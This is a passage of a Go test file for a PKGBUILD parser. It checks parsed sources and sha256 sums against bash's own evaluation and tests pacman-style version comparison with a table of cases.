_base="https://dl.example.org"
source=(
  "$_base/a-$pkgver.tar.gz"
  "$_base/b-$pkgver.tar.gz"
)
sha256sums=(
  '` + sumA + `' # first
  "` + sumC + `" # second
)
package() { :; }
`,
		},
	}

	type bashEval struct {
		Pkgver  string              `json:"pkgver"`
		Pkgrel  string              `json:"pkgrel"`
		Epoch   string              `json:"epoch"`
		Sources map[string][]string `json:"sources"`
		Sums    map[string][]string `json:"sums"`
	}

	pyPath, err := exec.LookPath("python3")
	if err != nil {
		t.Skip("python3 not found on PATH")
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			pb, reason := parseCleanPKGBUILD(tc.pb)
			if reason != "" {
				t.Fatalf("parseCleanPKGBUILD failed: %s", reason)
			}
			// Source only the header in bash (matching makepkg's sourcing phase) and dump arrays via NUL-delimited python3.
			script := `set -e
CARCH=x86_64
` + tc.pb + `
` + pyPath + ` -c '
import json, sys
out = {"pkgver": sys.argv[1], "pkgrel": sys.argv[2], "epoch": sys.argv[3], "sources": {}, "sums": {}}
i = 4
while i < len(sys.argv):
    kind, key, n = sys.argv[i], sys.argv[i+1], int(sys.argv[i+2])
    vals = sys.argv[i+3:i+3+n]
    out[kind][key] = vals
    i += 3 + n
print(json.dumps(out))
' "$pkgver" "$pkgrel" "${epoch:-}" \
  sources source "${#source[@]}" "${source[@]}" \
  sources source_x86_64 "${#source_x86_64[@]}" "${source_x86_64[@]}" \
  sums sha256sums "${#sha256sums[@]}" "${sha256sums[@]}" \
  sums sha256sums_x86_64 "${#sha256sums_x86_64[@]}" "${sha256sums_x86_64[@]}"
`
			cmd := exec.Command(bashPath, "-c", script)
			out, err := cmd.CombinedOutput()
			if err != nil {
				t.Fatalf("bash eval failed: %v\n%s", err, out)
			}
			var got bashEval
			if err := json.Unmarshal(out, &got); err != nil {
				t.Fatalf("unmarshal bash eval: %v\n%s", err, out)
			}
			if got.Pkgver != pb.scalars["pkgver"] || got.Pkgrel != pb.scalars["pkgrel"] || got.Epoch != pb.scalars["epoch"] {
				t.Fatalf("scalar mismatch: bash=%+v go=%+v", got, pb.scalars)
			}
			for k, want := range pb.sources {
				if !slices.Equal(got.Sources[k], want) {
					t.Fatalf("source %s mismatch: bash=%v go=%v", k, got.Sources[k], want)
				}
			}
			for k, want := range pb.sums {
				if !slices.Equal(got.Sums[k], want) {
					t.Fatalf("sums %s mismatch: bash=%v go=%v", k, got.Sums[k], want)
				}
			}
		})
	}
}

func TestVerCmp(t *testing.T) {
	cases := []struct {
		a, b string
		want int
	}{
		{"1.2.0-1", "1.3.0-1", -1},
		{"1.2.0-1", "0.9.0-1", 1},
		{"1.2.0-1", "main-1", 1},
		{"1:1.0-1", "2.0-1", 1},
		{"1.0a-1", "1.0-1", -1},
		{"1.0.a-1", "1.0-1", 1},
		{"1.0_rc1-1", "1.0-1", 1},
		{"1.0.1-1", "1.0-1", 1},
		{"1.2.0-1", "1.2.0-2", -1},
		{"1.02-1", "1.2-1", 0},
		{"1.002-1", "1.2-1", 0},
		{"1.0-1", "1.0-1", 0},
		{"1.0..1-1", "1.0.1-1", 1},
		{"1.0.a-1", "1.0a-1", 1},
		{"1.0-1", "1.0", 0},
		{"1.0_1-1", "1.0.1-1", 0},
		{"1.0a1-1", "1.0a2-1", -1},
		{"1.0a-1", "1.0b-1", -1},
		{"1.0-1", "1.0.0-1", -1},
		{"2026.01.01-1", "2026.1.1-1", 0},
		{"1.2.0rc1-1", "1.2.0-1", -1},
		{"1.2.0.rc1-1", "1.2.0-1", 1},
		{"1.2.0-1.1", "1.2.0-1.2", -1},
		{"1.2.0-1.1", "1.2.0-2", -1},
	}
	for _, tc := range cases {
		if got := VerCmp(tc.a, tc.b); got != tc.want {
			t.Errorf("VerCmp(%q, %q) = %d, want %d", tc.a, tc.b, got, tc.want)
		}
		if got := VerCmp(tc.b, tc.a); got != -tc.want {
			t.Errorf("VerCmp(%q, %q) = %d, want %d", tc.b, tc.a, got, -tc.want)
		}
	}
}
